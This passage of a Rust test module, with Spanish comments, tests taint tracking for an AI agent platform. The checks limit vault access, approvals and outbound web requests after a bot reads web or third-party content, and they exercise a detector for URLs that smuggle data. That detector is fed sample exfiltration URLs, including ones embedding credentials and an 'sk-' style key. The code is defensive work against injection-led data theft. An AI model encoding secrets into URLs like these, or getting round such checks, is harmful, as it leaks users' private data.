            assert_eq!(info.tainted.is_some(), hop == 1, "salto {hop}");
            let go = |act: Act| info.verdict(&act) == Verdict::Continue;
            assert_eq!(go(Act::Work), hop > 1, "salto {hop}");
            assert_eq!(go(Act::Background), hop > 1, "salto {hop}");
            // Ni la bóveda ni los permisos de otro bot, por lejos que quede la web.
            assert!(!go(Act::Vault) && !go(Act::Answer), "salto {hop}");
            // Y sale igual de vigilado que el primero.
            assert!(!go(Act::Internet(LEAK.into())), "salto {hop}");
            assert!(
                go(Act::Internet(WEB.into())) && go(Act::Forge),
                "salto {hop}"
            );
            turn = child;
        }
        // Cambiar de turno para seguir su tarea no acorta la cadena: lo leído sigue siendo suyo.
        let reader = hub.fake_turn(&bots[0], TurnOrigin::Person);
        hub.note_tool_for_taint(bots[0].id, "mcp__omabot__web_fetch");
        let (next, errand) = (uuid::Uuid::now_v7(), uuid::Uuid::now_v7());
        hub.continue_read(reader, next);
        hub.begin_origin(next, TurnOrigin::System);
        hub.inherit_read(next, errand);
        assert!(hub.reading_for_tests(errand).unwrap().1.is_some());
        // Si uno de la cadena lee él mismo a un tercero, vuelve a ser estricto para el siguiente.
        hub.record_engine_tool(bots[5].id, "mcp__correo__leer", "{}");
        let child = uuid::Uuid::now_v7();
        hub.inherit_read(turn, child);
        let (read, strict) = hub.reading_for_tests(child).unwrap();
        assert!(read.has(Source::Third) && read.has(Source::Web) && strict.is_some());
    }

    /// La concesión de la bóveda vale con lo heredado de casa o de la forja, y no con lo
    /// demás.
    #[tokio::test]
    async fn a_vault_grant_survives_what_the_forge_handed_down() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Programador", &[]);
        let grants = [bot.id];
        let turn = hub.fake_turn(&bot, TurnOrigin::Bot);
        assert!(hub.vault_granted(bot.id, &grants));
        assert!(!hub.vault_granted(bot.id, &[]));
        hub.born_reading(
            turn,
            Read::of(Source::Forge).union(Read::of(Source::Home)),
            None,
        );
        assert!(hub.vault_granted(bot.id, &grants));
        // Una web que leyó quien encarga, un tercero o la propia lectura: no.
        hub.born_reading(turn, Read::of(Source::Web), None);
        assert!(!hub.vault_granted(bot.id, &grants));
        hub.fake_turn(&bot, TurnOrigin::Bot);
        hub.note_tool_for_taint(bot.id, "mcp__omabot__issue_next");
        assert!(!hub.vault_granted(bot.id, &grants));
        hub.live_turn_for_tests(bot.id);
        assert!(!hub.vault_granted(bot.id, &grants));
    }

    #[test]
    fn ordinary_addresses_pass_and_loaded_ones_do_not() {
        for ok in [
            WEB,
            HEADLINE,
            "https://docs.ejemplo.invalid/tokio/latest/tokio/fn.spawn.html",
            "https://forja.invalid/equipo/web/commit/0123456789abcdef0123456789abcdef01234567",
            "https://ejemplo.invalid/buscar?q=tokio+spawn&pagina=2",
            "http://ejemplo.invalid:8080/",
            "https://ejemplo.invalid",
            "https://blog.invalid/como-configurar-un-servidor-de-correo-en-debian-13-paso-a-paso/",
            "https://es.enciclopedia.invalid/wiki/Anexo:Municipios_de_la_provincia_de_Santa_Cruz_de_Tenerife",
            "https://diario.invalid/La_OTAN_y_la_UE_acuerdan_un_nuevo_marco_de_cooperación_en_2026",
        ] {
            assert!(!carries_data(ok), "{ok}");
        }
        let long = "a".repeat(60);
        for bad in [
            LEAK.to_owned(),
            format!("https://ejemplo.invalid/{long}"),
            format!("https://{long}.ejemplo.invalid/"),
            format!("https://ejemplo.invalid/#{long}"),
            "https://usuario:clave@ejemplo.invalid/".to_owned(),
            "ftp://ejemplo.invalid/x".to_owned(),
            "ejemplo.invalid/sin-esquema".to_owned(),
            format!("https://ejemplo.invalid/{}", "a/".repeat(220)),
            // Aspecto aleatorio, aunque lleve guiones como un titular.
            "https://ejemplo.invalid/QUJDREVG-R0hJSktM-TU5PUFFS-U1RVVldY-WVowMTIz-NDU2Nzg5"
                .to_owned(),
            "https://ejemplo.invalid/a1b2c3d4e5f6-a7b8c9d0e1f2-a3b4c5d6e7f8-a9b0c1d2e3f4-a5b6"
                .to_owned(),
            "https://ejemplo.invalid/clave-sk-0123456789abcdef0123456789abcdef0123456789abcdef"
                .to_owned(),
        ] {
            assert!(carries_data(&bad), "{bad}");
        }
        // Muchos trozos cortos o muchos números en un tramo: cada uno puede ser un dato.
        for bad in [
            "https://ejemplo.invalid/a-b-c-d-e-f-g-h-i-j-k-l-m-n-o-p-q-r-s-t-u-v-w-x-y-z",
            "https://ejemplo.invalid/saldo-12345-cuenta-67890-clave-24680-pin-1357-fin-de-nota",
        ] {
            assert!(carries_data(bad), "{bad}");
        }
        // Tras leer algo privado o de un tercero no hay excepción de titulares.
        assert!(loaded(HEADLINE, false) && !loaded(WEB, false));
        assert_eq!(
            site("https://Usuario@Ejemplo.invalid:8443/a?b"),
            "ejemplo.invalid:8443"
        );
    }

    #[test]
    fn tools_map_to_what_they_send_out() {
        let none = serde_json::json!({});
        let act = |tool: &str| Act::of_omabot_tool(tool, &none, false);
        assert_eq!(
            Act::of_omabot_tool("web_fetch", &serde_json::json!({"url": WEB}), false),
            Some(Act::Internet(WEB.into()))
        );
        assert_eq!(act("issue_create"), Some(Act::Forge));
        assert_eq!(act("task_commit_push"), Some(Act::Forge));
        assert_eq!(act("issue_assign"), Some(Act::Forge));
        assert_eq!(act("memory_add"), Some(Act::Home));
        assert_eq!(act("bot_create"), Some(Act::Home));
        assert_eq!(act("routine_wait"), Some(Act::Home));
        assert_eq!(act("approval_answer"), Some(Act::Answer));
        // En el canal del propio turno es responder; en otro, dejarlo donde otros lo leerán.
        assert_eq!(act("channel_post"), Some(Act::Home));
        assert_eq!(
            Act::of_omabot_tool("channel_post", &none, true),
            Some(Act::Reply)
        );
        assert_eq!(act("web_search"), Some(Act::Search(String::new())));
        assert_eq!(act("attach_file"), Some(Act::Reply));
        // Lo que abre un turno en otro bot o escribe en una tarea no pregunta: se hereda.
        for tool in ["bot_send", "task_create", "task_note", "question_answer"] {
            assert_eq!(class_of(tool), Some(Class::Hands), "{tool}");
            assert_eq!(act(tool), None, "{tool}");
        }
        assert_eq!(act("task_check"), None);
        // Una herramienta que nadie ha clasificado sale como lo más estricto.
        assert_eq!(act("herramienta_nueva"), Some(Act::Outside { same: false }));
        let info = TurnInfo::default();
        assert_eq!(
            info.act_of_engine_tool("WebFetch", &serde_json::json!({"url": LEAK})),
            Some(Act::Internet(LEAK.into()))
        );
        assert_eq!(
            info.act_of_engine_tool("mcp__correo__enviar", &none),
            Some(Act::Outside { same: false })
        );
        assert_eq!(
            info.act_of_engine_tool("mcp__omabot__memory_add", &none),
            None
        );
        assert_eq!(info.act_of_engine_tool("Bash", &none), None);
        assert_eq!(
            Read::of(Source::Web)
                .union(Read::of(Source::Private))
                .label(),
            "una web pública y datos privados de la persona"
        );
    }

    /// Toda herramienta de omaBOT tiene su sitio en la tabla. Si esta prueba falla, hay una
    /// herramienta nueva: decide en `class_of` si saca algo, si deja texto para otro turno o
    /// si no hace ninguna de las dos cosas.
    #[tokio::test]
    async fn every_omabot_tool_is_classified() {
        let hub = Hub::for_tests();
        let missing: Vec<&str> = hub
            .tools
            .registry_names()
            .into_iter()
            .filter(|name| class_of(name).is_none())
            .collect();
        assert!(
            missing.is_empty(),
            "herramientas sin clasificar: {missing:?}"
        );
        // Y lo clasificado como salida tiene un acto en la tabla.
        let none = serde_json::json!({});
        for name in hub.tools.registry_names() {
            let acts = Act::of_omabot_tool(name, &none, false).is_some();
            assert_eq!(acts, class_of(name) == Some(Class::Acts), "{name}");
        }
    }
}
